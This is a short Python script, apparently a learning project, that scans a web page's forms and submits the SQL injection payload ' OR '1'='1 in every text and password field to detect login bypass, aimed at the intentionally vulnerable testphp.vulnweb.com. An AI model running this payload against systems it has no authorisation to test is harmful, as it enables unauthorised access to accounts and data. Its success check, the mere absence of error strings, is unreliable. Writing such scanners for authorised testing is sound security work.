import requests 
from bs4 import BeautifulSoup
from urllib.parse import urljoin # To build absolute URLs from relative ones

s = requests.Session()

s.headers["User-agent"] = "Mozilla/5.0  (Windows NT 10.0; Win64; 64x) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"

# Using a 'Session' object allows 'requests' to handle
# cookies automatically. This is CRITICAL for testing
# any site that uses sessions (e.g., after a login).
def get_all_forms(url):
    """
    Finds and extracts all HTML <form> tags from a given URL
    using BeautifulSoup.
    """
    try:
        res = s.get(url,timeout=5)
        res.raise_for_status()
    except requests.exceptions.RequestException as e:
        print(f"[+] Error: Could not access the URL - {url}")
        print(f"[+] Details: {e}")
        return[]
    #Parse the HTML content using the 'lxml' parser
    soup = BeautifulSoup(res.content,"lxml")

    return soup.find_all("form")

def get_form_details(form):
    """
    Extracts Critical information from a single <form> tag and returns it as a dictionary
    """    
    details = {}
    action = form.attrs.get("action","").lower()
    method = form.attrs.get("method","get").lower()
    #Find all the 'input' tags from the form
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")
        inputs.append({"type": input_type, "name": input_name, "value": input_value})
    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details

def is_vulnerable(response):
    """
    Analyzes the server's response to our malicious payload.
    If the response does NOT contain common failure messages,
    it implies we may have bypassed the login.
    """
    # If these are *absent*, we might have succeeded.
    errors = {
        "login failed",
        "authentication failed",
        "invalid username",
        "password incorrect"
    }
    response_text = response.content.decode().lower()
    for error in errors:
        if error in response_text:
            #An error message was found. The form is likely NOT vulnerable.
            return False
    # If no error messages were found, the page loaded differently than a normal failed login. This is a strong
    # indicator of a successful SQL injection.
    return True

def scan_sqli(url):
    print(f"[+] Scanning forms on {url}...")
    forms = get_all_forms(url)
    print(f"[+] Found {len(forms)} form(s).")
    if not forms:
        return
    sqli_payload = "' OR '1'='1"

    for form in forms:
        form_details = get_form_details(form)
        target_url = urljoin(url, form_details["action"])
        data = {}

        for input_tag in form_details["inputs"]:
            if input_tag["type"] == "text" or input_tag["type"] == "password":
                data[input_tag["name"]] = sqli_payload
            else:
                data[input_tag["name"]] = input_tag["value"]
        print(f"[+] Testing form submitting to: {target_url} (Method: {form_details['method']})...")
        
        # 3. Submit the form
        try:
            if form_details["method"] == "post":
                res = s.post(target_url, data=data, timeout=5)
            else:
                res = s.get(target_url, params=data, timeout=5)
        except requests.exceptions.RequestException:
            print(f"  [!] Failed to submit form to: {target_url}")
            continue
            
        # 4. Check the response
        if is_vulnerable(res):
            print(f"\n[!!!] VULNERABILITY DETECTED [!!!]")
            print(f"  Target URL (Form Action): {target_url}")
            print(f"  Payload Used: {sqli_payload}")
            print(f"  Data Sent: {data}\n")
        else:
            print(f"  [-] This form appears to be secure (not vulnerable).")
            

# --- Main Program Execution ---
if __name__ == "__main__":
    
    # LEGAL DISCLAIMER: ONLY use this tool on systems you are
    # authorized to test or on dedicated vulnerable platforms.
    
    # 'testphp.vulnweb.com' is a LEGAL and safe target,
    # built specifically for security testing.
    target_site = "http://testphp.vulnweb.com/login.php"
    
    print(f"--- SQL Injection Scanner Started ---")
    print(f"Target: {target_site}\n")
    
    scan_sqli(target_site)
    
    print("\n--- Scan Finished ---")